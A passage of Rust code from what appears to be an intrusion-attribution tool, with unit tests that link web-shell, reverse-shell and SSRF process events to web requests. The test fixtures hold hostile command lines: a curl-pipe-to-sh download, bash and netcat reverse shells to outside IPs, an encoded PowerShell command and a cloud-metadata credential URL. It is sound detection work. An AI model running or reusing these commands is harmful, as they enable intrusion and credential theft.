                    top.reasons.join(", "),
                    scanners_filtered
                ),
            };
        }

        // Tier 3B: Multiple tied or weak candidates -> abstain cleanly and surface top <= 3 for analyst review!
        let ambig: Vec<FrontDoorCandidate> = cands
            .iter()
            .take(MAX_FRONT_DOOR_CANDIDATES)
            .map(|c| FrontDoorCandidate {
                vhost: c.ev.vhost.clone(),
                method: c.ev.method.clone(),
                route: c.ev.path.clone(),
                client_ip: c.ev.client_ip.clone(),
                lag_ms: c.lag,
                score: (c.score * 10.0).round() / 10.0,
            })
            .collect();
        return FrontDoorAttribution {
            status: FrontDoorStatus::Ambiguous,
            tier: FrontDoorTier::None,
            confidence: 0.0,
            vhost: None,
            method: None,
            route: None,
            web_worker: chain.web_worker_name.clone(),
            attacker_ips: Vec::new(),
            trigger_event_uids: Vec::new(),
            trigger_sources: cands
                .iter()
                .take(MAX_FRONT_DOOR_CANDIDATES)
                .map(|c| c.ev.source_type.clone())
                .collect::<BTreeSet<_>>()
                .into_iter()
                .take(MAX_FRONT_DOOR_SOURCES)
                .collect(),
            process_chain: chain.process_chain.clone(),
            scanners_filtered,
            candidate_count: cands.len() as u32,
            ambiguous_candidates: ambig,
            evidence_summary: format!(
                "Web-worker RCE confirmed on {}, but {} non-blocked web candidates were too close/weak (top {:.1} vs runner-up {:.1}) without LB/trace logs; abstained from blaming a single IP.",
                host,
                cands.len(),
                top.score,
                runner
            ),
        };
    }

    // Tier 3B (LB fallback): Matching LB hops existed on `upstream_host`, but without a trace ID
    // or unique corroborated tight-lag IP+vhost match we downgrade cleanly to `Ambiguous` instead
    // of blindly blaming the nearest LB row at 0.96 confidence!
    if !matching_lbs.is_empty() {
        let ambig: Vec<FrontDoorCandidate> = matching_lbs
            .iter()
            .take(MAX_FRONT_DOOR_CANDIDATES)
            .map(|lb| FrontDoorCandidate {
                vhost: lb.vhost.clone(),
                method: lb.method.clone(),
                route: lb.path.clone(),
                client_ip: lb.xff_ip.clone(),
                lag_ms: t0_spawn - lb.event_time_ms,
                score: 0.0,
            })
            .collect();
        return FrontDoorAttribution {
            status: FrontDoorStatus::Ambiguous,
            tier: FrontDoorTier::None,
            confidence: 0.0,
            vhost: None,
            method: None,
            route: None,
            web_worker: chain.web_worker_name.clone(),
            attacker_ips: Vec::new(),
            trigger_event_uids: Vec::new(),
            trigger_sources: matching_lbs
                .iter()
                .take(MAX_FRONT_DOOR_CANDIDATES)
                .map(|lb| lb.source_type.clone())
                .filter(|s| !s.trim().is_empty())
                .collect::<BTreeSet<_>>()
                .into_iter()
                .take(MAX_FRONT_DOOR_SOURCES)
                .collect(),
            process_chain: chain.process_chain.clone(),
            scanners_filtered,
            candidate_count: matching_lbs.len() as u32,
            ambiguous_candidates: ambig,
            evidence_summary: format!(
                "Web-worker RCE confirmed on {}, with {} uncorroborated/ambiguous LB hop(s) lacking trace ID or unique tight-lag (<= {}ms) IP+vhost match; downgraded to ambiguous.",
                host,
                matching_lbs.len(),
                MAX_TIER1_TIGHT_LB_LAG_MS
            ),
        };
    }

    // Tier 3C: Web-worker RCE confirmed, but zero non-blocked CDN events in causal window.
    FrontDoorAttribution {
        status: FrontDoorStatus::NoCausalWebMatch,
        tier: FrontDoorTier::None,
        confidence: 0.0,
        vhost: None,
        method: None,
        route: None,
        web_worker: chain.web_worker_name.clone(),
        attacker_ips: Vec::new(),
        trigger_event_uids: Vec::new(),
        trigger_sources: Vec::new(),
        process_chain: chain.process_chain.clone(),
        scanners_filtered,
        candidate_count: 0,
        ambiguous_candidates: Vec::new(),
        evidence_summary: format!(
            "Web-worker RCE confirmed on {}, but zero non-blocked web requests preceded shell spawn within {}ms ({scanners_filtered} blocked scanner probes ignored).",
            host, MAX_SINGLE_SHOT_CAUSAL_LAG_MS
        ),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn mk_proc(
        uid: &str,
        ts: i64,
        pid: u32,
        ppid: u32,
        name: &str,
        parent: &str,
        cmd: &str,
        user: &str,
        novel: bool,
    ) -> EdrProcessEvent {
        EdrProcessEvent {
            event_uid: uid.into(),
            event_time_ms: ts,
            host: "web-shop-07".into(),
            pid,
            ppid,
            name: name.into(),
            parent_name: parent.into(),
            cmd_line: cmd.into(),
            parent_cmd_line: String::new(),
            user: user.into(),
            is_novel_pair: novel,
            is_novel_cmd: novel,
        }
    }

    fn mk_web(
        uid: &str,
        ts: i64,
        vhost: &str,
        method: &str,
        path: &str,
        ip: &str,
        code: u16,
        disp: u8,
        dur: u64,
        admitted: bool,
    ) -> WebFrontDoorEvent {
        WebFrontDoorEvent {
            event_uid: uid.into(),
            event_time_ms: ts,
            source_type: "cloudflare".into(),
            vhost: vhost.into(),
            method: method.into(),
            path: path.into(),
            query_string: String::new(),
            client_ip: ip.into(),
            client_asn: Some(205100),
            status_code: code,
            disposition_id: disp,
            duration_ms: Some(dur),
            bot_score: Some(12),
            trace_id: None,
            route_admitted: admitted,
        }
    }

    #[test]
    fn suppresses_sre_ssh_and_monitoring_noise_and_abstains_on_non_web_breach() {
        let t0 = 1_798_020_000_000i64;
        // 1. On-call SRE SSH session running whoami + hostname + id -> BenignEnterpriseNoise!
        let sre_evts = vec![
            mk_proc("p1", t0, 7000, 1200, "bash", "sshd", "-bash", "dan", true),
            mk_proc("p2", t0 + 1000, 7001, 7000, "whoami", "bash", "whoami", "dan", true),
            mk_proc("p3", t0 + 2000, 7002, 7000, "hostname", "bash", "hostname", "dan", true),
            mk_proc("p4", t0 + 3000, 7003, 7000, "id", "bash", "id", "dan", true),
        ];
        let sre_chain = analyze_edr_process_chain(&sre_evts);
        assert_eq!(sre_chain.kind, EdrBreachKind::BenignEnterpriseNoise);

        // 2. Real SSH intrusion running curl|sh DURING live CDN scanner storm -> NonWebBreach + NonWebOrigin abstention!
        let ssh_breach = vec![
            mk_proc(
                "s1",
                t0,
                7100,
                1200,
                "bash",
                "sshd",
                "bash -c 'curl -s http://185.100.87.4/linpeas.sh | sh'",
                "svc-ops",
                true,
            ),
            mk_proc("s2", t0 + 500, 7101, 7100, "whoami", "bash", "whoami", "svc-ops", true),
        ];
        let non_web = analyze_edr_process_chain(&ssh_breach);
        assert_eq!(non_web.kind, EdrBreachKind::NonWebBreach);
        let scanners = vec![
            mk_web("sc1", t0 - 200, "shop.corp.example", "POST", "/.env", "91.240.118.77", 403, 2, 15, false),
            mk_web("sc2", t0 - 150, "shop.corp.example", "POST", "/wp-login.php", "91.240.118.88", 200, 1, 25, false),
        ];
        let attr = attribute_web_front_door("web-shop-07", &non_web, &scanners, &[], &[]);
        assert_eq!(attr.status, FrontDoorStatus::NonWebOrigin);
        assert!(attr.attacker_ips.is_empty());
    }

    #[test]
    fn hard_mode_rotating_ip_webshell_phase_locks_by_route_amid_scanners() {
        let t0 = 1_798_020_000_000i64;
        let edr = vec![
            mk_proc("e1", t0, 8000, 2001, "sh", "php-fpm8.2", "sh -c whoami", "www-data", true),
            mk_proc("e2", t0 + 25, 8001, 8000, "whoami", "sh", "whoami", "www-data", true),
            mk_proc("e3", t0 + 5200, 8010, 2001, "sh", "php-fpm8.2", "sh -c hostname", "www-data", true),
            mk_proc("e4", t0 + 5230, 8011, 8010, "hostname", "sh", "hostname", "www-data", true),
            mk_proc("e5", t0 + 13_400, 8020, 2001, "sh", "php-fpm8.2", "sh -c id", "www-data", true),
            mk_proc("e6", t0 + 13_420, 8021, 8020, "id", "sh", "id", "www-data", true),
        ];
        let chain = analyze_edr_process_chain(&edr);
        assert_eq!(chain.kind, EdrBreachKind::WebWorkerRce);
        assert_eq!(chain.shell_spawns.len(), 3);

        // Attacker rotates residential IP on EVERY command, surrounded by noisy scanners!
        let mut web = vec![
            mk_web("atk1", t0 - 210, "shop.corp.example", "POST", "/uploads/avatar.php", "73.100.1.10", 200, 1, 260, false),
            mk_web("atk2", t0 + 5200 - 195, "shop.corp.example", "POST", "/uploads/avatar.php", "73.117.1.11", 200, 1, 240, false),
            mk_web("atk3", t0 + 13_400 - 220, "shop.corp.example", "POST", "/uploads/avatar.php", "73.134.1.12", 200, 1, 275, false),
        ];
        for i in 0..40 {
            web.push(mk_web(
                &format!("scan-{i}"),
                t0 - 1000 + i * 400,
                "shop.corp.example",
                "GET",
                "/.env",
                &format!("91.240.118.{}", 10 + i),
                403,
                2,
                14,
                false,
            ));
        }

        let attr = attribute_web_front_door("web-shop-07", &chain, &web, &[], &[]);
        assert_eq!(attr.status, FrontDoorStatus::Attributed);
        assert_eq!(attr.tier, FrontDoorTier::TimeseriesPhaseLockRoute);
        assert_eq!(attr.route.as_deref(), Some("/uploads/avatar.php"));
        assert_eq!(attr.attacker_ips.len(), 3);
        assert_eq!(attr.trigger_event_uids, vec!["atk1", "atk2", "atk3"]);
    }

    #[test]
    fn hard_mode_single_shot_zero_day_on_busy_admitted_login_abstains_cleanly() {
        let t0 = 1_798_020_000_000i64;
        let edr = vec![
            mk_proc("e1", t0, 9000, 2001, "bash", "java", "bash -c 'bash -i >& /dev/tcp/54.210.10.5/4444 0>&1'", "tomcat", true),
            mk_proc("e2", t0 + 1000, 9001, 9000, "whoami", "bash", "whoami", "tomcat", true),
            mk_proc("e3", t0 + 2500, 9002, 9000, "hostname", "bash", "hostname", "tomcat", true),
        ];
        let chain = analyze_edr_process_chain(&edr);
        assert_eq!(chain.kind, EdrBreachKind::WebWorkerRce);

        // 3 identical fast 55ms POST /login requests from 3 normal users right before T0, unrelated C2 IP, NO LB logs!
        let web = vec![
            mk_web("u1", t0 - 200, "shop.corp.example", "POST", "/login", "203.0.113.10", 200, 1, 55, true),
            mk_web("u2", t0 - 250, "shop.corp.example", "POST", "/login", "203.0.113.20", 200, 1, 58, true),
            mk_web("u3", t0 - 300, "shop.corp.example", "POST", "/login", "203.0.113.30", 200, 1, 52, true),
        ];
        let attr = attribute_web_front_door("web-shop-07", &chain, &web, &[], &[]);
        assert_eq!(attr.status, FrontDoorStatus::Ambiguous);
        assert!(attr.attacker_ips.is_empty());
        assert_eq!(attr.ambiguous_candidates.len(), 3);
    }

    #[test]
    fn hard_mode_ssrf_and_oast_dns_callbacks_attributed_with_url_echo_and_blind_post_phase_lock() {
        let t0 = 1_798_020_000_000i64;

        // 1. Blind POST SSRF (ZERO callback clues in URL — payload hidden in POST body!) triggering 3 OAST DNS callbacks!
        let dns = vec![
            EdrDnsQueryEvent {
                event_uid: "d1".into(),
                event_time_ms: t0,
                host: "web-shop-07".into(),
                query_hostname: "k9m2p4q8r1.oast.pro".into(),
                process_name: "java".into(),
                is_novel_domain: true,
                fleet_prevalence_hosts: Some(1),
            },
            EdrDnsQueryEvent {
                event_uid: "d2".into(),
                event_time_ms: t0 + 4_300,
                host: "web-shop-07".into(),
                query_hostname: "x7z3w5v9n2.oast.pro".into(),
                process_name: "java".into(),
                is_novel_domain: true,
                fleet_prevalence_hosts: Some(1),
            },
            EdrDnsQueryEvent {
                event_uid: "d3".into(),
                event_time_ms: t0 + 11_100,
                host: "web-shop-07".into(),
                query_hostname: "m4b8c2f6h9.oast.pro".into(),
                process_name: "java".into(),
                is_novel_domain: true,
                fleet_prevalence_hosts: Some(1),
            },
        ];
        let ssrf_chain = analyze_web_ssrf_callbacks("web-shop-07", &dns, &[], vec!["shop".into()]);
        assert_eq!(ssrf_chain.kind, EdrBreachKind::SsrfOobCallback);
        assert_eq!(ssrf_chain.shell_spawns.len(), 3);

        // Clean POSTs to /api/v2/webhook-test with ZERO query string + 30 random scanner hits!
        let mut web = vec![
            mk_web("w1", t0 - 190, "shop.corp.example", "POST", "/api/v2/webhook-test", "185.220.101.44", 200, 1, 310, true),
            mk_web("w2", t0 + 4_300 - 205, "shop.corp.example", "POST", "/api/v2/webhook-test", "185.220.101.44", 200, 1, 295, true),
            mk_web("w3", t0 + 11_100 - 180, "shop.corp.example", "POST", "/api/v2/webhook-test", "185.220.101.44", 200, 1, 320, true),
        ];
        for i in 0..30 {
            web.push(mk_web(
                &format!("sc-{i}"),
                t0 - 500 + i * 450,
                "shop.corp.example",
                "GET",
                "/.env",
                &format!("91.240.118.{}", 10 + i),
                403,
                2,
                10,
                false,
            ));
        }
        let attr = attribute_web_front_door("web-shop-07", &ssrf_chain, &web, &[], &[]);
        assert_eq!(attr.status, FrontDoorStatus::Attributed);
        assert_eq!(attr.tier, FrontDoorTier::TimeseriesPhaseLockIp);
        assert_eq!(attr.attacker_ips, vec!["185.220.101.44"]);

        // 2. Single-shot IMDS SSRF (`169.254.169.254`) with URL echo!
        let imds_net = vec![EdrOutboundNetEvent {
            event_time_ms: t0,
            host: "web-shop-07".into(),
            dst_ip: "169.254.169.254".into(),
            dst_port: 80,
            dst_asn: None,
            process_name: "node".into(),
            pid: Some(2001),
            is_novel: true,
        }];
        let imds_chain = analyze_web_ssrf_callbacks("web-shop-07", &[], &imds_net, vec!["shop".into()]);
        assert_eq!(imds_chain.kind, EdrBreachKind::SsrfOobCallback);
        let mut imds_req = mk_web("imds1", t0 - 160, "shop.corp.example", "GET", "/api/v2/fetch", "45.155.205.9", 200, 1, 140, true);
        imds_req.query_string = "url=http://169.254.169.254/latest/meta-data/iam/security-credentials/".into();
        let imds_attr = attribute_web_front_door("web-shop-07", &imds_chain, &[imds_req], &[], &imds_net);
        assert_eq!(imds_attr.status, FrontDoorStatus::Attributed);
        assert_eq!(imds_attr.tier, FrontDoorTier::SingleShotCausal);
        assert_eq!(imds_attr.attacker_ips, vec!["45.155.205.9"]);
    }

    #[test]
    fn single_shot_busy_admitted_route_abstains_without_strong_anchor() {
        let t0 = 1_766_500_000_000i64;
        let edr = vec![mk_proc(
            "p1",
            t0,
            5001,
            400,
            "sh",
            "node",
            "sh -c 'bash -i >& /dev/tcp/198.51.100.250/4444 0>&1'",
            "www-data",
            true,
        )];
        let chain = analyze_edr_process_chain(&edr);
        assert_eq!(chain.kind, EdrBreachKind::WebWorkerRce);

        // Two innocent users on an admitted POST /login route: one happens to have moderate 450ms
        // latency + low BotScore + tight lag (circumstantial sum = 7.0), while the other is slower
        // to match lag (score = 4.5). Without a strong anchor (C2 IP/ASN, >=1s stall, URL echo, or
        // novel route), the engine MUST abstain and NEVER blame an innocent user!
        let mut user_a = mk_web("u1", t0 - 150, "shop.corp.example", "POST", "/login", "203.0.113.10", 200, 1, 450, true);
        user_a.bot_score = Some(18);
        let user_b = mk_web("u2", t0 - 1100, "shop.corp.example", "POST", "/login", "203.0.113.11", 200, 1, 180, true);

        let attr = attribute_web_front_door("web-shop-07", &chain, &[user_a, user_b], &[], &[]);
        assert_eq!(attr.status, FrontDoorStatus::Ambiguous);
        assert!(attr.attacker_ips.is_empty());
        assert_eq!(attr.ambiguous_candidates.len(), 2);
    }

    #[test]
    fn shellless_direct_web_worker_recon_is_caught_and_attributed() {
        let t0 = 1_766_510_000_000i64;
        // Java `Runtime.getRuntime().exec("whoami")` + `exec("id")` directly under `java` (NO `sh`!)
        let edr = vec![
            mk_proc("p1", t0, 6101, 500, "whoami", "java", "whoami", "tomcat", true),
            mk_proc("p2", t0 + 3_200, 6102, 500, "id", "java", "id", "tomcat", true),
        ];
        let chain = analyze_edr_process_chain(&edr);
        assert_eq!(chain.kind, EdrBreachKind::WebWorkerRce);
        assert_eq!(chain.web_worker_name.as_deref(), Some("java"));
        assert_eq!(chain.shell_spawns.len(), 2);

        let web = vec![
            mk_web("w1", t0 - 140, "shop.corp.example", "POST", "/api/v1/render", "198.51.100.88", 200, 1, 210, true),
            mk_web("w2", t0 + 3_200 - 155, "shop.corp.example", "POST", "/api/v1/render", "198.51.100.88", 200, 1, 225, true),
        ];
        let attr = attribute_web_front_door("web-shop-07", &chain, &web, &[], &[]);
        assert_eq!(attr.status, FrontDoorStatus::Attributed);
        assert_eq!(attr.tier, FrontDoorTier::TimeseriesPhaseLockIp);
        assert_eq!(attr.attacker_ips, vec!["198.51.100.88"]);
    }

    #[test]
    fn habitual_legacy_web_cmd_suppressed_while_novel_cmd_on_same_worker_caught() {
        let t0 = 1_766_520_000_000i64;
        // Legacy IIS app legitimately spawns `w3wp.exe -> cmd.exe /c pdfgen.bat` every minute (habitual -> novel=false)
        let mut edr = vec![
            mk_proc("legit1", t0 - 20_000, 7001, 1420, "cmd.exe", "w3wp.exe", "cmd.exe /c C:\\app\\pdfgen.bat 101", "iis apppool\\shop", false),
            mk_proc("legit2", t0 - 10_000, 7002, 1420, "cmd.exe", "w3wp.exe", "cmd.exe /c C:\\app\\pdfgen.bat 102", "iis apppool\\shop", false),
            mk_proc("legit3", t0 + 2_000, 7003, 1420, "cmd.exe", "w3wp.exe", "cmd.exe /c C:\\app\\pdfgen.bat 103", "iis apppool\\shop", false),
        ];
        // Pure habitual noise alone MUST stay BenignEnterpriseNoise!
        assert_eq!(analyze_edr_process_chain(&edr).kind, EdrBreachKind::BenignEnterpriseNoise);

        // Now an attacker abuses the SAME `w3wp.exe -> cmd.exe` parent-child pair (so pair is habitual,
        // `is_novel_pair = false`, ONLY `is_novel_cmd = true`!) to run `whoami` & `hostname`!
        let mut atk1 = mk_proc("atk1", t0, 7101, 1420, "cmd.exe", "w3wp.exe", "cmd.exe /c whoami", "iis apppool\\shop", false);
        atk1.is_novel_cmd = true;
        let mut atk2 = mk_proc("atk2", t0 + 4_500, 7102, 1420, "cmd.exe", "w3wp.exe", "cmd.exe /c hostname", "iis apppool\\shop", false);
        atk2.is_novel_cmd = true;
        edr.push(atk1);
        edr.push(atk2);

        let chain = analyze_edr_process_chain(&edr);
        assert_eq!(chain.kind, EdrBreachKind::WebWorkerRce);
        // Only the 2 novel attacker cmd spawns (NOT the 3 habitual pdfgen.bat spawns!) enter phase-lock!
        assert_eq!(chain.shell_spawns.len(), 2);

        let web = vec![
            mk_web("legit_req", t0 - 10_100, "shop.corp.example", "POST", "/reports/pdf", "203.0.113.5", 200, 1, 180, true),
            mk_web("atk_req1", t0 - 130, "shop.corp.example", "POST", "/uploads/shell.aspx", "198.51.100.99", 200, 1, 240, false),
            mk_web("atk_req2", t0 + 4_500 - 145, "shop.corp.example", "POST", "/uploads/shell.aspx", "198.51.100.99", 200, 1, 250, false),
        ];
        let attr = attribute_web_front_door("web-shop-07", &chain, &web, &[], &[]);
        assert_eq!(attr.status, FrontDoorStatus::Attributed);
        assert_eq!(attr.tier, FrontDoorTier::TimeseriesPhaseLockIp);
        assert_eq!(attr.attacker_ips, vec!["198.51.100.99"]);
    }

    #[test]
    fn real_world_wsus_crushftp_and_rocketmq_captures_classify_accurately() {
        let t0 = 1_766_530_000_000i64;
        // 1. Real WSUS CVE-2025-59287: wsusservice.exe -> cmd.exe -> powershell -ec ...
        let wsus = vec![
            mk_proc("w1", t0, 8101, 700, "cmd.exe", "wsusservice.exe", "cmd.exe /c \"whoami;net user /domain; ipconfig /all\"", "nt authority\\network service", true),
            mk_proc("w2", t0 + 400, 8102, 8101, "powershell.exe", "cmd.exe", "powershell.exe -ec JAByAD0AIAAoACYAewBlAGMAaABvAA==", "nt authority\\network service", true),
        ];
        let wsus_chain = analyze_edr_process_chain(&wsus);
        assert_eq!(wsus_chain.kind, EdrBreachKind::WebWorkerRce);
        assert_eq!(wsus_chain.web_worker_name.as_deref(), Some("wsusservice.exe"));

        // 2. Real CrushFTP CVE: crushftpservice.exe -> cmd.exe /c whoami
        let crush = vec![mk_proc(
            "c1", t0, 8201, 701, "cmd.exe", "crushftpservice.exe", "cmd.exe /c whoami", "nt authority\\system", true,
        )];
        let crush_chain = analyze_edr_process_chain(&crush);
        assert_eq!(crush_chain.kind, EdrBreachKind::WebWorkerRce);
        assert_eq!(crush_chain.web_worker_name.as_deref(), Some("crushftpservice.exe"));

        // 3. Real RocketMQ Linux RCE (missing parent `-`): dash `sh -c $@|sh . echo nc ... -e /bin/bash`
        let rocket = vec![mk_proc(
            "r1", t0, 8301, 1, "dash", "-", "sh -c $@|sh . echo nc 192.168.196.133 4444 -e /bin/bash", "root", true,
        )];
        let rocket_chain = analyze_edr_process_chain(&rocket);
        assert_eq!(rocket_chain.kind, EdrBreachKind::NonWebBreach);
    }

    #[test]
    fn python_gunicorn_and_uvicorn_web_worker_rce_uses_parent_cmdline_not_child() {
        let t0 = 1_766_540_000_000i64;

        // 1. Long-running `python3 -m uvicorn app.main:app` (parent event NOT in window,
        //    only `parent_cmd_line` on the child `sh` event!) spawning `sh -c whoami` + `id`.
        let mut sh1 = mk_proc("u1", t0, 9101, 500, "sh", "python3", "sh -c whoami", "appuser", true);
        sh1.parent_cmd_line = "python3 -m uvicorn app.main:app --host 0.0.0.0 --port 8000".into();
        let mut sh2 = mk_proc("u2", t0 + 3_000, 9102, 500, "sh", "python3", "sh -c id", "appuser", true);
        sh2.parent_cmd_line = "python3 -m uvicorn app.main:app --host 0.0.0.0 --port 8000".into();
        let uvicorn_chain = analyze_edr_process_chain(&[sh1, sh2]);
        assert_eq!(uvicorn_chain.kind, EdrBreachKind::WebWorkerRce);
        assert_eq!(uvicorn_chain.web_worker_name.as_deref(), Some("python3"));
        assert_eq!(uvicorn_chain.shell_spawns.len(), 2);

        // 2. Parent `python3 /usr/bin/gunicorn wsgi:application` present in `by_pid`
        //    (child has empty `parent_cmd_line`) -> resolved from parent node's `cmd_line`!
        let parent_gunicorn = mk_proc(
            "g0",
            t0 - 1_000,
            600,
            1,
            "python3",
            "systemd",
            "python3 /usr/local/bin/gunicorn --workers 4 wsgi:application",
            "www-data",
            false,
        );
        let child_sh = mk_proc("g1", t0, 9201, 600, "bash", "python3", "bash -c 'whoami; id'", "www-data", true);
        let gunicorn_chain = analyze_edr_process_chain(&[parent_gunicorn, child_sh]);
        assert_eq!(gunicorn_chain.kind, EdrBreachKind::WebWorkerRce);
        assert_eq!(gunicorn_chain.web_worker_name.as_deref(), Some("python3"));

        // 3. Non-web Python batch job (`python3 /opt/batch/report.py`) whose CHILD mentions
        //    "uvicorn" in a grep command MUST NOT be misclassified as a WebWorkerRce!
        let mut batch_child1 = mk_proc(
            "b1",
            t0,
            9301,
            700,
            "sh",
            "python3",
            "sh -c 'grep uvicorn /var/log/app.log && whoami'",
            "batch",
            true,
        );
        batch_child1.parent_cmd_line = "python3 /opt/batch/report.py".into();
        let mut batch_child2 = mk_proc(
            "b2",
            t0 + 2_000,
            9302,
            700,
            "sh",
            "python3",
            "sh -c 'grep gunicorn /var/log/app.log && hostname'",
            "batch",
            true,
        );
        batch_child2.parent_cmd_line = "python3 /opt/batch/report.py".into();
        let batch_chain = analyze_edr_process_chain(&[batch_child1, batch_child2]);
        assert_ne!(
            batch_chain.kind,
            EdrBreachKind::WebWorkerRce,
            "child cmdline mentioning uvicorn/gunicorn must NEVER classify a non-web python batch parent as WebWorkerRce"
        );
    }

    #[test]
    fn tier1_lb_attribution_requires_trace_id_or_unique_tight_lag_ip_vhost_corroboration() {
        let t0 = 1_766_550_000_000i64;
        let edr = vec![mk_proc(
            "p1",
            t0,
            5100,
            400,
            "sh",
            "php-fpm8.2",
            "sh -c 'whoami; id'",
            "www-data",
            true,
        )];
        let chain = analyze_edr_process_chain(&edr);
        assert_eq!(chain.kind, EdrBreachKind::WebWorkerRce);

        // 1. Loose-lag (> 2s) uncorroborated LB hop MUST NOT award 0.96 -> downgrades to Ambiguous!
        let loose_lb = LbHopEvent {
            event_time_ms: t0 - 4_500,
            source_type: "aws_alb".into(),
            upstream_host: "web-shop-07".into(),
            vhost: "shop.corp.example".into(),
            xff_ip: "203.0.113.50".into(),
            method: "POST".into(),
            path: "/checkout".into(),
            status_code: 200,
            trace_id: None,
        };
        let loose_attr = attribute_web_front_door("web-shop-07", &chain, &[], &[loose_lb], &[]);
        assert_eq!(loose_attr.status, FrontDoorStatus::Ambiguous);
        assert!(loose_attr.attacker_ips.is_empty());
        assert_eq!(loose_attr.ambiguous_candidates.len(), 1);

        // 2. Multiple competing tight-lag LB hops without trace ID MUST NOT blindly blame the
        //    nearest LB row at 0.96 -> downgrades to Ambiguous!
        let busy_lb_1 = LbHopEvent {
            event_time_ms: t0 - 120,
            source_type: "aws_alb".into(),
            upstream_host: "web-shop-07".into(),
            vhost: "shop.corp.example".into(),
            xff_ip: "203.0.113.10".into(),
            method: "POST".into(),
            path: "/login".into(),
            status_code: 200,
            trace_id: None,
        };
        let busy_lb_2 = LbHopEvent {
            event_time_ms: t0 - 180,
            source_type: "aws_alb".into(),
            upstream_host: "web-shop-07".into(),
            vhost: "shop.corp.example".into(),
            xff_ip: "203.0.113.20".into(),
            method: "POST".into(),
            path: "/search".into(),
            status_code: 200,
            trace_id: None,
        };
        let busy_attr = attribute_web_front_door(
            "web-shop-07",
            &chain,
            &[],
            &[busy_lb_1.clone(), busy_lb_2.clone()],
            &[],
        );
        assert_eq!(busy_attr.status, FrontDoorStatus::Ambiguous);
        assert!(busy_attr.attacker_ips.is_empty());
        assert_eq!(busy_attr.ambiguous_candidates.len(), 2);

        // 3. Single unambiguous tight-lag (<= 2s) LB hop corroborated by exact IP + vhost + tight lag
        //    on the CDN edge event awards 0.96!
        let corroborated_web = mk_web(
            "cf-ok",
            t0 - 200,
            "shop.corp.example",
            "POST",
            "/login",
            "203.0.113.10",
            200,
            1,
            120,
            true,
        );
        let ok_attr = attribute_web_front_door(
            "web-shop-07",
            &chain,
            &[corroborated_web],
            &[busy_lb_1.clone()],
            &[],
        );
        assert_eq!(ok_attr.status, FrontDoorStatus::Attributed);
        assert_eq!(ok_attr.tier, FrontDoorTier::ExactTraceOrLb);
        assert!((ok_attr.confidence - 0.96).abs() < 1e-6);
        assert_eq!(ok_attr.attacker_ips, vec!["203.0.113.10"]);

        // 4. Exact trace_id join awards 0.99 EVEN amid competing LB hops!
        let mut traced_lb = busy_lb_2;
        traced_lb.trace_id = Some("req-trace-9988".into());
        let mut traced_web = mk_web(
            "cf-traced",
            t0 - 210,
            "shop.corp.example",
            "POST",
            "/search",
            "198.51.100.77",
            200,
            1,
            240,
            false,
        );
        traced_web.trace_id = Some("req-trace-9988".into());
        let trace_attr = attribute_web_front_door(
            "web-shop-07",
            &chain,
            &[traced_web],
            &[busy_lb_1, traced_lb],
            &[],
        );
        assert_eq!(trace_attr.status, FrontDoorStatus::Attributed);
        assert_eq!(trace_attr.tier, FrontDoorTier::ExactTraceOrLb);
        assert!((trace_attr.confidence - 0.99).abs() < 1e-6);
        assert_eq!(trace_attr.attacker_ips, vec!["198.51.100.77"]);
    }

    fn webshell_chain(t0: i64) -> EdrProcessChainAnalysis {
        let chain = analyze_edr_process_chain(&[
            mk_proc("e1", t0, 8000, 2001, "sh", "php-fpm8.2", "sh -c whoami", "www-data", true),
            mk_proc("e2", t0 + 5_200, 8010, 2001, "sh", "php-fpm8.2", "sh -c hostname", "www-data", true),
            mk_proc("e3", t0 + 13_400, 8020, 2001, "sh", "php-fpm8.2", "sh -c id", "www-data", true),
        ]);
        assert_eq!(chain.kind, EdrBreachKind::WebWorkerRce);
        chain
    }

    #[test]
    fn webshell_answering_with_an_error_status_is_attributed_from_the_callback_address() {
        let t0 = 1_798_020_000_000i64;
        let chain = webshell_chain(t0);
        // The server called back to the address that sent the requests.
        let net = vec![EdrOutboundNetEvent {
            event_time_ms: t0 + 300,
            host: "web-shop-07".into(),
            dst_ip: "73.100.1.10".into(),
            dst_port: 4444,
            dst_asn: None,
            process_name: "sh".into(),
            pid: Some(8000),
            is_novel: true,
        }];
        for code in [403u16, 404, 429, 451] {
            let mut web: Vec<WebFrontDoorEvent> = [(0, 210), (5_200, 195), (13_400, 220)]
                .iter()
                .enumerate()
                .map(|(i, (at, lag))| {
                    mk_web(&format!("atk{i}"), t0 + at - lag, "shop.corp.example", "POST", "/uploads/avatar.php", "73.100.1.10", code, 1, 260, false)
                })
                .collect();
            // Normal browsing and WAF-blocked scanners around it.
            for i in 0..20 {
                web.push(mk_web(&format!("scan-{i}"), t0 - 500 + i * 700, "shop.corp.example", "GET", "/.env", "91.240.118.10", 403, 2, 14, false));
            }
            web.push(mk_web("user", t0 - 900, "shop.corp.example", "GET", "/", "203.0.113.7", 200, 1, 40, true));
            // Without that evidence nobody is blamed, least of all the user who got a 200.
            let weak = attribute_web_front_door("web-shop-07", &chain, &web, &[], &[]);
            assert_ne!(weak.status, FrontDoorStatus::Attributed, "status {code}: {}", weak.evidence_summary);
            assert!(weak.attacker_ips.is_empty());

            let attr = attribute_web_front_door("web-shop-07", &chain, &web, &[], &net);
            assert_eq!(attr.status, FrontDoorStatus::Attributed, "status {code}: {}", attr.evidence_summary);
            assert_eq!(attr.attacker_ips, vec!["73.100.1.10"]);
            assert_eq!(attr.trigger_event_uids, vec!["atk0", "atk1", "atk2"]);
        }
    }

    #[test]
    fn single_shot_exploit_with_error_status_is_attributed_on_direct_evidence() {
        let t0 = 1_798_020_000_000i64;
        let net = vec![EdrOutboundNetEvent {
            event_time_ms: t0,
            host: "web-shop-07".into(),
            dst_ip: "169.254.169.254".into(),
            dst_port: 80,
            dst_asn: None,
            process_name: "node".into(),
            pid: Some(2001),
            is_novel: true,
        }];
        let chain = analyze_web_ssrf_callbacks("web-shop-07", &[], &net, vec!["shop".into()]);
        let mut req = mk_web("ssrf", t0 - 160, "shop.corp.example", "GET", "/api/v2/fetch", "45.155.205.9", 404, 1, 140, true);
        req.query_string = "url=http://169.254.169.254/latest/meta-data/".into();
        // An innocent request that succeeded must not take the blame.
        let innocent = mk_web("ok", t0 - 100, "shop.corp.example", "POST", "/cart", "203.0.113.7", 200, 1, 450, false);
        let attr = attribute_web_front_door("web-shop-07", &chain, &[req.clone(), innocent], &[], &net);
        assert_eq!(attr.status, FrontDoorStatus::Attributed, "{}", attr.evidence_summary);
        assert_eq!(attr.attacker_ips, vec!["45.155.205.9"]);

        // The same request blocked by the WAF never reached the server.
        req.disposition_id = 2;
        let blocked = attribute_web_front_door("web-shop-07", &chain, &[req], &[], &net);
